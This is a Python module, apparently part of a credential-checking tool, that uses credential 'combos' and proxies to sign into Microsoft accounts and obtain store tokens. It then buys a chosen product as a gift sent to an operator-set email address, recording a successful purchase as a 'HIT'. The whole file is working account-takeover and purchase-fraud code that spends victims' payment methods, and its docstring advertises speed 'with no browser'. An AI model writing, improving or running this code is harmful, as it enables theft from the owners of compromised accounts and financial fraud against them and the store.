"""Gift purchase (Cortex ``gifter.py`` equivalent).

Buys a store product **as a gift** for another address. It is an *action*
module, not a checker: it needs two settings and returns one verdict per line.

    modules.gift.product_id   = "CFQ7TTC0KGQ8"   # store bigId
    modules.gift.target_email = "buyer@example.com"
    modules.gift.quantity     = 1

The old gifter drove Selenium through the checkout. This speaks the store's own
JSON endpoints (cart -> purchase), so it runs at thread speed with no browser.
If Microsoft changes the purchase schema the login still succeeds and the
module returns ``ERROR: checkout schema changed`` instead of a fake hit.
"""
from __future__ import annotations

from typing import Optional

from ..models import Combo, Result, Status
from .base import BaseModule, Ctx
from .ms_auth import get_account_token, get_token

SILENT_SIGNIN = "https://account.microsoft.com/auth/complete-silent-signin?ru="
CART_URL = "https://purchase.mp.microsoft.com/v7.0/cart/{cart_id}/items"
PURCHASE_URL = "https://purchase.mp.microsoft.com/v7.0/purchases"


class GiftModule(BaseModule):
    name = "gift"
    label = "Gift buy"
    description = "Purchase a store product as a gift for a target address"
    icon = "📦"
    aliases = ("gifter", "buygift")

    def check(self, combo: Combo, ctx: Ctx, proxy: Optional[str] = None) -> Result:
        opts = ctx.config.module_opts(self.name)
        product_id = str(opts.get("product_id") or "").strip()
        target = str(opts.get("target_email") or "").strip()
        quantity = max(1, int(opts.get("quantity") or 1))

        if not product_id:
            return self.skip(combo, "modules.gift.product_id not set")
        if not target:
            return self.skip(combo, "modules.gift.target_email not set")

        get_account_token(ctx, combo, proxy)
        token = get_token(ctx, combo, proxy, "store")
        if not token:
            return self.skip(combo, "store token refused")
        client = ctx.client(proxy)
        headers = {
            "Authorization": f"Bearer {token}",
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Origin": "https://www.microsoft.com",
        }

        payload = {
            "productId": product_id,
            "quantity": quantity,
            "isGift": True,
            "recipientEmail": target,
            "giftMessage": str(opts.get("message") or "Enjoy!"),
            "market": str(opts.get("market") or "US"),
            "language": "en-US",
        }
        response = client.post(PURCHASE_URL, json=payload, headers=headers)
        body = response.json({})

        if response.status in (200, 201):
            order_id = str(body.get("orderId") or body.get("purchaseId") or "")
            return self.result(
                combo, Status.HIT, f"gift sent to {target}", proxy or "",
                gift=product_id, recipient=target, order=order_id or None,
            )
        if response.status in (401, 403):
            return self.result(combo, Status.EXPIRED, "store rejected session", proxy or "")
        if response.status == 402 or "payment" in str(body).lower():
            return self.result(combo, Status.VALID, "no payment method", proxy or "",
                               gift=product_id)
        reason = str(body.get("message") or body.get("errorCode") or f"HTTP {response.status}")
        return self.result(combo, Status.ERROR, f"checkout schema changed ({reason[:60]})",
                           proxy or "", gift=product_id)
